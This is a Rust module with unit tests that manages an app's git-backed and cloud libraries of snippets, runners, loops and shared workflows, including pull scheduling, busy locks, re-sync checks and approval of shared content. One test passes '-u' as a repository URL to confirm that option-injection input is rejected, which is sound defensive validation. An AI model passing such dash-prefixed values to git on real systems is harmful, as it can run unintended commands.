//! `LibraryHub`: library configuration, runtime state, update schedule and
//! per-library lock.
//!
//! Pure: the clock, presets, git results and file reads come in as
//! parameters. The app owns one hub, moved out of `Settings` with
//! [`LibraryHub::take_from`] and written back with [`LibraryHub::write_into`]
//! before every save.

use std::collections::{HashMap, HashSet};

use uuid::Uuid;

use super::config::{AddError, is_duplicate, normalize_name, validate_new};
use super::resolve::{CopyError, local_loop_copy, local_runner_copy, local_snippet_copy};
use super::resync::{LocalChanges, ResyncConfirm, confirmation_for};
use super::state::{
    FireCheck, FireMode, find_loop, find_runner, find_shared_loop, loop_fire_check,
    reconcile_loops, reconcile_workflows, shared_workflow_runtime, turn_off,
};
use super::{
    FileError, GitFailure, LibItemKey, LibKind, LibLoop, LibRunner, LibSnippet, LibWorkflow,
    LibraryConfig, LoopContent, LoopOffReason, PULL_INTERVAL_SECS, ParsedLibrary, SharedLoopState,
    SharedRunnerConfirmation, SharedWorkflowState, SharedWorkflowStatus, WorkflowContent,
    WorkflowPin, WorkflowSwitchedOff,
};
use crate::workflow::{OnPass, Workflow};
use crate::{AgentPreset, Loop, Runner, Settings, Snippet};

/// The git operation running (or requested) on a library.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum JobKind {
    /// Pull fast-forward-only, or clone if the clone is missing.
    Update,
    /// Re-sync from repository.
    Resync,
    /// The local-changes check before a re-sync, started only by
    /// [`LibraryHub::request_resync`]. Not an update attempt.
    Check,
}

/// Runtime (not persisted) state of one library.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct LibRuntime {
    pub busy: Option<JobKind>,
    /// Unix seconds when the last update attempt started.
    pub last_attempt: Option<u64>,
    /// `None` = not read yet.
    pub items: Option<ParsedLibrary>,
    pub file_error: Option<FileError>,
    pub git_error: Option<GitFailure>,
}

/// What a background job must do.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct JobSpec {
    pub id: Uuid,
    pub kind: JobKind,
    pub url: String,
    pub branch: String,
}

/// The result of a background job: the git result and a fresh read of the
/// library file, always attempted.
#[derive(Clone, Debug, PartialEq)]
pub struct JobOutcome {
    pub id: Uuid,
    pub kind: JobKind,
    pub git: Result<(), GitFailure>,
    pub read: Result<ParsedLibrary, FileError>,
}

/// Side effects of [`LibraryHub::finish`] the app must report.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Effects {
    /// Shared loops switched off because their content changed.
    pub switched_off: Vec<String>,
    /// Shared workflows switched off because their content changed. Their
    /// states are kept (switched off), unlike a shared loop's.
    pub workflows_off: Vec<WorkflowSwitchedOff>,
}

/// Which actions of a library's Settings row are enabled.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct LibActions {
    /// Show the "operation in progress" text.
    pub busy: bool,
    pub pull_now: bool,
    pub resync: bool,
    pub remove: bool,
}

/// Answer to a click on "Re-sync from repository".
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ResyncRequest {
    /// The library is now busy with the local-changes check: run it off the
    /// UI thread and pass its result to [`LibraryHub::finish_check`].
    Check,
    /// Unknown, busy or held library: ignore without effect.
    Ignored,
}

/// What a finished local-changes check leads to.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum CheckDecision {
    /// No clone or no changes: the re-sync has started (the library is busy
    /// with it); run `spec` as a job.
    Start(JobSpec),
    Confirm(ResyncConfirm),
    /// No check was running for this library: nothing to do.
    Ignored,
}

/// Why a library was not removed.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RemoveError {
    /// An operation is in progress, or the startup cleanup holds it.
    Busy,
    NotFound,
}

/// Why a shared workflow could not be switched on.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SwitchOnWorkflowError {
    /// The item is not loaded: no longer shared, or its library is not loaded.
    Gone,
    /// The loaded content differs from the content the member was shown: they
    /// approve what they saw, not what arrived meanwhile.
    Changed,
}

/// The app's private lists a local copy is appended to.
pub struct LocalLists<'a> {
    pub snippets: &'a mut Vec<Snippet>,
    pub runners: &'a mut Vec<Runner>,
    pub loops: &'a mut Vec<Loop>,
}

/// A shared loop run the app must start.
#[derive(Clone, Debug, PartialEq)]
pub struct SharedFire {
    /// Stable id used in `running_loops`, so runs do not stack.
    pub run_id: Uuid,
    pub project_id: Uuid,
    pub name: String,
    /// The content checked against the approved one; the agent is built from it.
    pub content: LoopContent,
    /// The resolved local preset: never the toolbar's.
    pub preset_id: Uuid,
}

/// What [`LibraryHub::prepare_shared_fire`] decided.
#[derive(Clone, Debug, PartialEq)]
pub enum SharedFireOutcome {
    /// Run it: `last_run` was recorded.
    Fire(SharedFire),
    /// It would have run, but its agent does not resolve: its state was
    /// dropped as by "Turn off". Report it; spawn nothing.
    SwitchedOff(LoopOffReason),
    /// Nothing to do; nothing changed.
    Skip,
}

impl SharedFireOutcome {
    pub fn fire(self) -> Option<SharedFire> {
        match self {
            Self::Fire(fire) => Some(fire),
            Self::SwitchedOff(_) | Self::Skip => None,
        }
    }
}

impl SharedFire {
    /// The transient `Loop` used to spawn this run (`Loop::build_instance`)
    /// and to apply its `post_run`. It is never stored in `Settings.loops`.
    pub fn to_runtime_loop(&self) -> Loop {
        Loop {
            id: self.run_id,
            name: self.name.clone(),
            preset_id: Some(self.preset_id),
            project_id: self.project_id,
            auto_mode_presses: self.content.auto_mode_presses,
            prompt: self.content.prompt.clone(),
            schedule: self.content.schedule,
            post_run: self.content.post_run,
            enabled: true,
            last_run: None,
        }
    }
}

/// One library's section of a drop-down.
#[derive(Clone, Copy, Debug)]
pub struct MenuSection<'a> {
    pub config: &'a LibraryConfig,
    pub items: &'a ParsedLibrary,
}

/// Configured libraries, their persisted shared state and their runtime state.
#[derive(Clone, Debug, Default)]
pub struct LibraryHub {
    pub configs: Vec<LibraryConfig>,
    pub shared_loops: Vec<SharedLoopState>,
    /// Shared workflows the member has switched on at least once. Unlike
    /// `shared_loops`, a state stays when it is switched off, when the team
    /// changes the workflow, when the item is no longer shared, and when its
    /// library is hidden: only [`Self::remove_shared_workflow`] deletes it.
    pub shared_workflows: Vec<SharedWorkflowState>,
    pub runner_confirmations: Vec<SharedRunnerConfirmation>,
    runtime: HashMap<Uuid, LibRuntime>,
    startup_hold: bool,
    /// Libraries whose items come from muxel Cloud (a team's shared runners,
    /// snippets, loops and workflows) rather than git. Runtime only: never
    /// saved, never pulled, not listed in Settings → Libraries. Their
    /// shared-loop, shared-workflow and runner-confirmation state is kept like
    /// any library's.
    cloud: Vec<LibraryConfig>,
}

impl LibraryHub {
    // --- Persistence ---

    /// Move the persisted library fields out of `settings` (left empty).
    pub fn take_from(settings: &mut Settings) -> Self {
        Self {
            configs: std::mem::take(&mut settings.libraries),
            shared_loops: std::mem::take(&mut settings.shared_loops),
            shared_workflows: std::mem::take(&mut settings.shared_workflows),
            runner_confirmations: std::mem::take(&mut settings.shared_runner_confirmations),
            runtime: HashMap::new(),
            startup_hold: false,
            cloud: Vec::new(),
        }
    }

    pub fn write_into(&self, settings: &mut Settings) {
        settings.libraries = self.configs.clone();
        settings.shared_loops = self.shared_loops.clone();
        settings.shared_workflows = self.shared_workflows.clone();
        settings.shared_runner_confirmations = self.runner_confirmations.clone();
    }

    // --- Queries ---

    pub fn config(&self, id: Uuid) -> Option<&LibraryConfig> {
        self.configs.iter().chain(&self.cloud).find(|c| c.id == id)
    }

    /// A git library's config (not a muxel Cloud one): what jobs and the
    /// Settings → Libraries actions work on.
    fn git_config(&self, id: Uuid) -> Option<&LibraryConfig> {
        self.configs.iter().find(|c| c.id == id)
    }

    /// Whether library `id` comes from muxel Cloud.
    pub fn is_cloud(&self, id: Uuid) -> bool {
        self.cloud.iter().any(|c| c.id == id)
    }

    /// Show (`Some`) or hide (`None`) a muxel Cloud library. Showing new items
    /// reconciles its shared loops and workflows like a pull: a changed loop
    /// loses its state, a changed workflow is switched off and keeps it.
    /// Hiding keeps both states, since another window may still show it.
    pub fn set_cloud_library(
        &mut self,
        id: Uuid,
        name: &str,
        items: Option<ParsedLibrary>,
    ) -> Effects {
        let Some(parsed) = items else {
            if self.is_cloud(id) {
                self.cloud.retain(|c| c.id != id);
                self.runtime.remove(&id);
            }
            return Effects::default();
        };
        match self.cloud.iter_mut().find(|c| c.id == id) {
            Some(c) => c.name = name.to_string(),
            None => self.cloud.push(LibraryConfig {
                id,
                url: String::new(),
                branch: String::new(),
                name: name.to_string(),
                last_pull_ok: None,
            }),
        }
        let rt = self.runtime.entry(id).or_default();
        if rt.items.as_ref() == Some(&parsed) {
            return Effects::default();
        }
        let switched_off = reconcile_loops(id, &parsed, &mut self.shared_loops);
        let workflows_off = reconcile_workflows(id, &parsed, &mut self.shared_workflows);
        rt.items = Some(parsed);
        Effects {
            switched_off,
            workflows_off,
        }
    }

    pub fn runtime(&self, id: Uuid) -> Option<&LibRuntime> {
        self.config(id)?;
        self.runtime.get(&id)
    }

    pub fn items(&self, id: Uuid) -> Option<&ParsedLibrary> {
        self.runtime(id).and_then(|r| r.items.as_ref())
    }

    pub fn file_ok(&self, id: Uuid) -> bool {
        self.runtime(id).is_none_or(|r| r.file_error.is_none())
    }

    /// Busy for the schedule and the row: an operation in progress, or the
    /// startup cleanup still running.
    fn is_busy(&self, id: Uuid) -> bool {
        self.startup_hold || self.runtime.get(&id).is_some_and(|r| r.busy.is_some())
    }

    pub fn loaded_snippet(&self, key: &LibItemKey) -> Option<&LibSnippet> {
        if key.kind != LibKind::Snippet {
            return None;
        }
        self.items(key.library)?
            .snippets
            .iter()
            .find(|s| s.name == key.name)
    }

    pub fn loaded_runner(&self, key: &LibItemKey) -> Option<&LibRunner> {
        if key.kind != LibKind::Runner {
            return None;
        }
        find_runner(self.items(key.library)?, &key.name)
    }

    pub fn loaded_loop(&self, key: &LibItemKey) -> Option<&LibLoop> {
        if key.kind != LibKind::Loop {
            return None;
        }
        find_loop(self.items(key.library)?, &key.name)
    }

    /// The loaded shared workflow `item` of library `library`, by its team item
    /// id.
    pub fn loaded_workflow(&self, library: Uuid, item: Uuid) -> Option<&LibWorkflow> {
        self.items(library)?.workflows.iter().find(|w| w.id == item)
    }

    /// The member's state of shared workflow `item` of library `library`.
    pub fn shared_workflow(&self, library: Uuid, item: Uuid) -> Option<&SharedWorkflowState> {
        self.shared_workflows
            .iter()
            .find(|s| s.library == library && s.item == item)
    }

    /// Libraries, in add order, with at least one loaded item of `kind`, so a
    /// header is never drawn without rows.
    pub fn library_menu_sections(&self, kind: LibKind) -> Vec<MenuSection<'_>> {
        self.configs
            .iter()
            .chain(&self.cloud)
            .filter_map(|config| {
                let items = self.items(config.id)?;
                let has_items = match kind {
                    LibKind::Snippet => !items.snippets.is_empty(),
                    LibKind::Runner => !items.runners.is_empty(),
                    LibKind::Loop => !items.loops.is_empty(),
                };
                has_items.then_some(MenuSection { config, items })
            })
            .collect()
    }

    /// Enabled actions of library `id`'s row; all disabled while busy.
    pub fn actions(&self, id: Uuid) -> LibActions {
        if self.git_config(id).is_none() {
            return LibActions::default();
        }
        let free = !self.is_busy(id);
        LibActions {
            busy: !free,
            pull_now: free,
            resync: free,
            remove: free,
        }
    }

    // --- Configuration ---

    /// Add a library. The caller persists right after, and calls
    /// [`Self::rollback_add`] if saving fails.
    pub fn add(&mut self, url: &str, branch: &str, name: &str) -> Result<Uuid, AddError> {
        let (url, branch) = validate_new(url, branch)?;
        if is_duplicate(&self.configs, &url, &branch) {
            return Err(AddError::Duplicate);
        }
        let id = Uuid::new_v4();
        self.configs.push(LibraryConfig {
            id,
            url,
            branch,
            name: normalize_name(name),
            last_pull_ok: None,
        });
        Ok(id)
    }

    /// Undo [`Self::add`] when the settings could not be saved.
    pub fn rollback_add(&mut self, id: Uuid) {
        self.configs.retain(|c| c.id != id);
        self.runtime.remove(&id);
    }

    /// Change the display name (trimmed). Returns whether the library exists.
    pub fn rename(&mut self, id: Uuid, name: &str) -> bool {
        match self.configs.iter_mut().find(|c| c.id == id) {
            Some(c) => {
                c.name = normalize_name(name);
                true
            }
            None => false,
        }
    }

    /// Remove a library with its runtime state, switched-on loops and runner
    /// confirmations. Refused while busy; the caller deletes the clone.
    pub fn remove(&mut self, id: Uuid) -> Result<LibraryConfig, RemoveError> {
        let pos = self
            .configs
            .iter()
            .position(|c| c.id == id)
            .ok_or(RemoveError::NotFound)?;
        if self.is_busy(id) {
            return Err(RemoveError::Busy);
        }
        let config = self.configs.remove(pos);
        self.runtime.remove(&id);
        self.shared_loops.retain(|s| s.library != id);
        self.runner_confirmations.retain(|c| c.library != id);
        Ok(config)
    }

    // --- Schedule and lock ---

    /// Hold every update until [`Self::release_startup`], while the startup
    /// cleanup of the libraries folder runs.
    pub fn hold_startup(&mut self) {
        self.startup_hold = true;
    }

    /// End the startup hold; returns every configured library, to update now.
    pub fn release_startup(&mut self) -> Vec<Uuid> {
        self.startup_hold = false;
        self.configs.iter().map(|c| c.id).collect()
    }

    /// Free libraries never attempted, or last attempted at least
    /// `PULL_INTERVAL_SECS` before `now`.
    pub fn due_updates(&self, now: u64) -> Vec<Uuid> {
        if self.startup_hold {
            return Vec::new();
        }
        self.configs
            .iter()
            .filter(|c| {
                self.runtime.get(&c.id).is_none_or(|r| {
                    r.busy.is_none()
                        && r.last_attempt
                            .is_none_or(|t| now >= t.saturating_add(PULL_INTERVAL_SECS))
                })
            })
            .map(|c| c.id)
            .collect()
    }

    /// Start operation `kind` on library `id`: marks it busy and records the
    /// attempt. Unknown, busy or held → `None`. `Check` is never begun here.
    pub fn begin(&mut self, id: Uuid, kind: JobKind, now: u64) -> Option<JobSpec> {
        if kind == JobKind::Check || self.is_busy(id) {
            return None;
        }
        let config = self.git_config(id)?;
        let spec = JobSpec {
            id,
            kind,
            url: config.url.clone(),
            branch: config.branch.clone(),
        };
        let rt = self.runtime.entry(id).or_default();
        rt.busy = Some(kind);
        rt.last_attempt = Some(now);
        Some(spec)
    }

    /// Ask for a re-sync: a free library becomes busy with the local-changes
    /// check. Does not touch `last_attempt`.
    pub fn request_resync(&mut self, id: Uuid) -> ResyncRequest {
        if self.is_busy(id) || self.git_config(id).is_none() {
            return ResyncRequest::Ignored;
        }
        self.runtime.entry(id).or_default().busy = Some(JobKind::Check);
        ResyncRequest::Check
    }

    /// End the local-changes check of library `id`. No clone or no changes →
    /// the re-sync begins at once; otherwise the library is freed, unchanged,
    /// to ask for confirmation.
    pub fn finish_check(&mut self, id: Uuid, changes: LocalChanges, now: u64) -> CheckDecision {
        let checking = self.git_config(id).is_some()
            && self
                .runtime
                .get(&id)
                .is_some_and(|r| r.busy == Some(JobKind::Check));
        if !checking {
            return CheckDecision::Ignored;
        }
        if let Some(rt) = self.runtime.get_mut(&id) {
            rt.busy = None;
        }
        match confirmation_for(changes) {
            Some(confirm) => CheckDecision::Confirm(confirm),
            None => match self.begin(id, JobKind::Resync, now) {
                Some(spec) => CheckDecision::Start(spec),
                None => CheckDecision::Ignored,
            },
        }
    }

    /// Apply a finished job at `now`. A failed re-sync only records its git
    /// error and keeps everything else. Otherwise a successful read replaces
    /// the items and reconciles the shared loops; a failed read leaves no
    /// items and does not reconcile.
    pub fn finish(&mut self, outcome: JobOutcome, now: u64) -> Effects {
        let id = outcome.id;
        let Some(config) = self.configs.iter_mut().find(|c| c.id == id) else {
            return Effects::default();
        };
        let rt = self.runtime.entry(id).or_default();
        rt.busy = None;
        if outcome.kind == JobKind::Resync
            && let Err(e) = outcome.git
        {
            rt.git_error = Some(e);
            return Effects::default();
        }
        match outcome.git {
            Ok(()) => {
                rt.git_error = None;
                config.last_pull_ok = Some(now);
            }
            Err(e) => rt.git_error = Some(e),
        }
        match outcome.read {
            Ok(parsed) => {
                let switched_off = reconcile_loops(id, &parsed, &mut self.shared_loops);
                let workflows_off = reconcile_workflows(id, &parsed, &mut self.shared_workflows);
                rt.items = Some(parsed);
                rt.file_error = None;
                Effects {
                    switched_off,
                    workflows_off,
                }
            }
            Err(e) => {
                rt.items = Some(ParsedLibrary::default());
                rt.file_error = Some(e);
                Effects::default()
            }
        }
    }

    // --- Local copies ---

    /// Append a private copy of the loaded item `key` to its list and return
    /// its index. `toolbar_preset` is the agent of a copied loop without
    /// `preset`.
    pub fn make_local_copy(
        &self,
        key: &LibItemKey,
        presets: &[AgentPreset],
        toolbar_preset: Option<Uuid>,
        active_project: Option<Uuid>,
        now: u64,
        lists: LocalLists<'_>,
    ) -> Result<usize, CopyError> {
        match key.kind {
            LibKind::Snippet => {
                let item = self.loaded_snippet(key).ok_or(CopyError::Gone)?;
                lists.snippets.push(local_snippet_copy(item));
                Ok(lists.snippets.len() - 1)
            }
            LibKind::Runner => {
                let item = self.loaded_runner(key).ok_or(CopyError::Gone)?;
                lists.runners.push(local_runner_copy(item, presets)?);
                Ok(lists.runners.len() - 1)
            }
            LibKind::Loop => {
                let item = self.loaded_loop(key).ok_or(CopyError::Gone)?;
                let copy = local_loop_copy(item, presets, toolbar_preset, active_project, now)?;
                lists.loops.push(copy);
                Ok(lists.loops.len() - 1)
            }
        }
    }

    // --- Shared loop fire ---

    /// Decide whether shared loop `key` runs now: [`loop_fire_check`], not
    /// already running, and its project exists. When it would run but its
    /// agent does not resolve, it is switched off instead.
    pub fn prepare_shared_fire(
        &mut self,
        key: &LibItemKey,
        presets: &[AgentPreset],
        mode: FireMode,
        now: u64,
        active_runs: &HashSet<Uuid>,
        project_exists: &dyn Fn(Uuid) -> bool,
    ) -> SharedFireOutcome {
        if key.kind != LibKind::Loop {
            return SharedFireOutcome::Skip;
        }
        let check = loop_fire_check(
            find_shared_loop(&self.shared_loops, key.library, &key.name),
            self.loaded_loop(key),
            self.file_ok(key.library),
            presets,
            mode,
        );
        if let FireCheck::Skip(_) = check {
            return SharedFireOutcome::Skip;
        }
        let Some(state) = self
            .shared_loops
            .iter_mut()
            .find(|s| s.library == key.library && s.name == key.name)
        else {
            return SharedFireOutcome::Skip;
        };
        if active_runs.contains(&state.run_id) || !project_exists(state.project_id) {
            return SharedFireOutcome::Skip;
        }
        match check {
            FireCheck::Fire { content, preset_id } => {
                state.last_run = Some(now);
                SharedFireOutcome::Fire(SharedFire {
                    run_id: state.run_id,
                    project_id: state.project_id,
                    name: state.name.clone(),
                    content,
                    preset_id,
                })
            }
            FireCheck::SwitchOff(reason) => {
                turn_off(&mut self.shared_loops, key.library, &key.name);
                SharedFireOutcome::SwitchedOff(reason)
            }
            FireCheck::Skip(_) => SharedFireOutcome::Skip,
        }
    }

    // --- Shared workflows ---

    /// Every shared workflow state with the workflow the run engine and the
    /// Workflows view use for it on this computer and its status
    /// ([`shared_workflow_runtime`]), ordered by library, then name, then item.
    pub fn shared_workflow_runtimes(
        &self,
        presets: &[AgentPreset],
    ) -> Vec<(SharedWorkflowState, Workflow, SharedWorkflowStatus)> {
        let mut states: Vec<&SharedWorkflowState> = self.shared_workflows.iter().collect();
        states.sort_by(|a, b| (a.library, &a.name, a.item).cmp(&(b.library, &b.name, b.item)));
        states
            .into_iter()
            .map(|state| {
                let available = self.items(state.library).is_some() && self.file_ok(state.library);
                let (workflow, status) = shared_workflow_runtime(
                    state,
                    self.loaded_workflow(state.library, state.item),
                    available,
                    presets,
                );
                (state.clone(), workflow, status)
            })
            .collect()
    }

    /// Switch shared workflow `item` of `library` on with the content the
    /// member was `shown`, in `project_id`, with their agent `pins` and their
    /// choices for what happens on a pass and for tasks. Refused when the item
    /// is not loaded, and when the loaded content is no longer what was shown.
    /// Creates the state the first time; later it updates the existing one,
    /// keeping its `run_id`. Returns the `run_id`.
    #[allow(clippy::too_many_arguments)]
    pub fn switch_on_workflow(
        &mut self,
        library: Uuid,
        item: Uuid,
        shown: &WorkflowContent,
        project_id: Uuid,
        pins: Vec<WorkflowPin>,
        on_pass: OnPass,
        task_on_changes: bool,
    ) -> Result<Uuid, SwitchOnWorkflowError> {
        let loaded = self
            .loaded_workflow(library, item)
            .ok_or(SwitchOnWorkflowError::Gone)?;
        if loaded.content != *shown {
            return Err(SwitchOnWorkflowError::Changed);
        }
        let name = loaded.name.clone();
        let position = self
            .shared_workflows
            .iter()
            .position(|s| s.library == library && s.item == item);
        // The one thing an earlier state keeps is its `run_id`, so the run
        // history and the kept worktrees stay with it. Every other field is
        // set here, so a field added to the state is decided here.
        let run_id = position.map_or_else(Uuid::new_v4, |i| self.shared_workflows[i].run_id);
        let state = SharedWorkflowState {
            library,
            item,
            name,
            run_id,
            project_id,
            enabled: true,
            approved: shown.clone(),
            pins,
            on_pass,
            task_on_changes,
        };
        match position {
            Some(i) => self.shared_workflows[i] = state,
            None => self.shared_workflows.push(state),
        }
        Ok(run_id)
    }

    /// Switch a shared workflow off. Always allowed. The state, its approved
    /// content and its `run_id` are kept. Returns whether it was on.
    pub fn switch_off_workflow(&mut self, library: Uuid, item: Uuid) -> bool {
        match self
            .shared_workflows
            .iter_mut()
            .find(|s| s.library == library && s.item == item)
        {
            Some(state) => std::mem::replace(&mut state.enabled, false),
            None => false,
        }
    }

    /// Delete a shared workflow's state, as the member removing it. Returns its
    /// `run_id` so the caller can remove its run history.
    pub fn remove_shared_workflow(&mut self, library: Uuid, item: Uuid) -> Option<Uuid> {
        let pos = self
            .shared_workflows
            .iter()
            .position(|s| s.library == library && s.item == item)?;
        Some(self.shared_workflows.remove(pos).run_id)
    }
}

/// Top-level `LIB_DIR` entries to delete at startup: every name that is not
/// exactly the id of a configured library.
pub fn stale_lib_dir_entries(names: &[String], ids: &[Uuid]) -> Vec<String> {
    let keep: HashSet<String> = ids.iter().map(Uuid::to_string).collect();
    names
        .iter()
        .filter(|n| !keep.contains(n.as_str()))
        .cloned()
        .collect()
}

#[cfg(test)]
mod tests {
    use std::collections::HashSet;

    use super::{
        CheckDecision, JobKind, JobOutcome, LibActions, LibraryHub, LocalLists, RemoveError,
        ResyncRequest, SharedFire, SharedFireOutcome, stale_lib_dir_entries,
    };
    use crate::library::config::AddError;
    use crate::library::parse::parse_library;
    use crate::library::resolve::CopyError;
    use crate::library::resync::{LocalChanges, ResyncConfirm};
    use crate::library::state::FireMode;
    use crate::library::{
        FileError, GitFailure, LibItemKey, LibKind, LoopContent, LoopOffReason, ParsedLibrary,
        RunnerContent, SharedLoopState, SharedRunnerConfirmation,
    };
    use crate::{AgentPreset, Loop, LoopSchedule, PostRunAction, Runner, Settings, Snippet};
    use uuid::Uuid;

    const T0: u64 = 1000;
    const CLAUDE_ID: Uuid = Uuid::from_u128(0xC1);
    const PROJECT: Uuid = Uuid::from_u128(0x50);

    const LIB_FILE: &str = r#"
[[snippets]]
name = "A"
text = "alpha"
submit = true

[[runners]]
name = "R"
prompt = "review"
preset = "Claude"
auto_mode_presses = 2

[[runners]]
name = "Lost"
prompt = "x"
preset = "Nope"

[[loops]]
name = "L"
prompt = "go"
preset = "Claude"
auto_mode_presses = 1
schedule = { kind = "every_hours", hours = 1 }
post_run = "exit"
"#;

    fn claude() -> Vec<AgentPreset> {
        let mut p = AgentPreset::shell();
        p.name = "Claude".to_string();
        p.id = CLAUDE_ID;
        vec![p]
    }

    fn parsed(text: &str) -> ParsedLibrary {
        parse_library(text).expect("library file parses")
    }

    fn key(library: Uuid, kind: LibKind, name: &str) -> LibItemKey {
        LibItemKey {
            library,
            kind,
            name: name.to_string(),
        }
    }

    fn approved_l() -> LoopContent {
        LoopContent {
            prompt: "go".to_string(),
            preset: Some("Claude".to_string()),
            auto_mode_presses: 1,
            schedule: LoopSchedule::EveryHours { hours: 1 },
            post_run: PostRunAction::Exit,
        }
    }

    fn outcome(
        id: Uuid,
        kind: JobKind,
        git: Result<(), GitFailure>,
        read: Result<ParsedLibrary, FileError>,
    ) -> JobOutcome {
        JobOutcome {
            id,
            kind,
            git,
            read,
        }
    }

    fn failed() -> GitFailure {
        GitFailure::Failed {
            detail: "boom".to_string(),
        }
    }

    fn loaded_hub() -> (LibraryHub, Uuid) {
        let mut hub = LibraryHub::default();
        let id = hub.add("file:///R", "", "").expect("add");
        hub.begin(id, JobKind::Update, T0).expect("begin");
        let fx = hub.finish(
            outcome(id, JobKind::Update, Ok(()), Ok(parsed(LIB_FILE))),
            T0,
        );
        assert!(fx.switched_off.is_empty());
        (hub, id)
    }

    fn hub_with_loop_on() -> (LibraryHub, Uuid, Uuid) {
        let (mut hub, id) = loaded_hub();
        let run_id = Uuid::from_u128(0xF00);
        hub.shared_loops.push(SharedLoopState {
            library: id,
            name: "L".to_string(),
            run_id,
            project_id: PROJECT,
            last_run: Some(T0),
            approved: approved_l(),
            pinned_preset_id: None,
        });
        (hub, id, run_id)
    }

    // --- add / rollback ---

    #[test]
    fn add_trims_validates_and_rejects_duplicates() {
        let mut hub = LibraryHub::default();
        let id = hub.add("  file:///R  ", " main ", "  Team ").expect("add");
        let cfg = hub.config(id).expect("configured");
        assert_eq!(cfg.url, "file:///R");
        assert_eq!(cfg.branch, "main");
        assert_eq!(cfg.name, "Team");
        assert_eq!(cfg.last_pull_ok, None);
        assert_eq!(hub.add("file:///R", "main", ""), Err(AddError::Duplicate));
        // The empty branch is its own value.
        assert!(hub.add("file:///R", "", "").is_ok());
        assert_eq!(hub.add("   ", "", ""), Err(AddError::EmptyUrl));
        assert_eq!(hub.add("-u", "", ""), Err(AddError::UrlStartsWithDash));
        assert_eq!(hub.configs.len(), 2);
    }

    #[test]
    fn rollback_add_removes_the_new_library() {
        let mut hub = LibraryHub::default();
        let keep = hub.add("file:///K", "", "").expect("add");
        let id = hub.add("file:///R", "", "").expect("add");
        hub.rollback_add(id);
        assert_eq!(hub.configs.len(), 1);
        assert_eq!(hub.configs[0].id, keep);
        assert!(hub.config(id).is_none());
        assert_eq!(hub.actions(id), LibActions::default());
    }

    // --- Schedule ---

    #[test]
    fn due_after_pull_interval_from_last_attempt() {
        let mut hub = LibraryHub::default();
        let id = hub.add("file:///R", "", "").expect("add");
        assert_eq!(hub.due_updates(0), vec![id]);
        hub.begin(id, JobKind::Update, 1000).expect("begin");
        hub.finish(outcome(id, JobKind::Update, Ok(()), Ok(parsed(""))), 1000);
        assert!(hub.due_updates(1299).is_empty());
        assert_eq!(hub.due_updates(1300), vec![id]);
    }

    #[test]
    fn due_updates_skips_busy_libraries() {
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///A", "", "").expect("add");
        let b = hub.add("file:///B", "", "").expect("add");
        hub.begin(a, JobKind::Update, 0).expect("begin");
        assert_eq!(hub.due_updates(10_000), vec![b]);
    }

    #[test]
    fn pull_now_counts_as_last_attempt_and_does_not_stack() {
        let (mut hub, id) = loaded_hub();
        let spec = hub.begin(id, JobKind::Update, T0 + 60).expect("pull now");
        assert_eq!(spec.id, id);
        assert_eq!(spec.kind, JobKind::Update);
        assert_eq!(spec.url, "file:///R");
        assert_eq!(spec.branch, "");
        // A second Pull now while the first runs is ignored.
        assert!(hub.begin(id, JobKind::Update, T0 + 61).is_none());
        assert!(hub.begin(id, JobKind::Resync, T0 + 61).is_none());
        hub.finish(
            outcome(id, JobKind::Update, Ok(()), Ok(parsed(LIB_FILE))),
            T0 + 70,
        );
        assert!(hub.due_updates(T0 + 359).is_empty());
        assert_eq!(hub.due_updates(T0 + 360), vec![id]);
    }

    #[test]
    fn begin_unknown_library_is_none() {
        let mut hub = LibraryHub::default();
        assert!(hub.begin(Uuid::from_u128(9), JobKind::Update, 0).is_none());
    }

    // --- Startup hold ---

    #[test]
    fn startup_hold_blocks_begin_and_due_and_release_returns_all() {
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///A", "", "").expect("add");
        hub.hold_startup();
        let b = hub.add("file:///B", "", "").expect("add during hold");
        assert!(hub.due_updates(10_000).is_empty());
        assert!(hub.begin(a, JobKind::Update, 0).is_none());
        assert!(hub.begin(b, JobKind::Update, 0).is_none());
        assert_eq!(hub.runtime(a).and_then(|r| r.last_attempt), None);
        assert_eq!(hub.release_startup(), vec![a, b]);
        assert!(hub.begin(a, JobKind::Update, 0).is_some());
    }

    // --- Actions ---

    #[test]
    fn actions_disabled_while_busy_enabled_after_finish() {
        let (mut hub, id) = loaded_hub();
        let free = LibActions {
            busy: false,
            pull_now: true,
            resync: true,
            remove: true,
        };
        let busy = LibActions {
            busy: true,
            pull_now: false,
            resync: false,
            remove: false,
        };
        assert_eq!(hub.actions(id), free);
        hub.begin(id, JobKind::Update, T0 + 1).expect("begin");
        assert_eq!(hub.actions(id), busy);
        assert_eq!(hub.remove(id), Err(RemoveError::Busy));
        assert!(hub.config(id).is_some());
        assert_eq!(hub.request_resync(id), ResyncRequest::Ignored);
        hub.finish(
            outcome(id, JobKind::Update, Err(failed()), Ok(parsed(""))),
            T0 + 2,
        );
        assert_eq!(hub.actions(id), free);
        assert_eq!(hub.request_resync(id), ResyncRequest::Check);
    }

    // --- Local-changes check before a re-sync ---

    const BUSY_ACTIONS: LibActions = LibActions {
        busy: true,
        pull_now: false,
        resync: false,
        remove: false,
    };
    const FREE_ACTIONS: LibActions = LibActions {
        busy: false,
        pull_now: true,
        resync: true,
        remove: true,
    };

    #[test]
    fn request_resync_starts_the_check_and_holds_the_library() {
        let (mut hub, id) = loaded_hub();
        let attempt = hub.runtime(id).unwrap().last_attempt;
        assert_eq!(hub.request_resync(id), ResyncRequest::Check);
        assert_eq!(hub.runtime(id).unwrap().busy, Some(JobKind::Check));
        assert_eq!(hub.actions(id), BUSY_ACTIONS);
        assert_eq!(hub.request_resync(id), ResyncRequest::Ignored);
        assert!(hub.begin(id, JobKind::Update, T0 + 1).is_none());
        assert!(hub.begin(id, JobKind::Resync, T0 + 1).is_none());
        assert_eq!(hub.remove(id), Err(RemoveError::Busy));
        assert!(
            !hub.due_updates(T0 + 10 * crate::library::PULL_INTERVAL_SECS)
                .contains(&id)
        );
        // The check is not an update attempt.
        assert_eq!(hub.runtime(id).unwrap().last_attempt, attempt);
    }

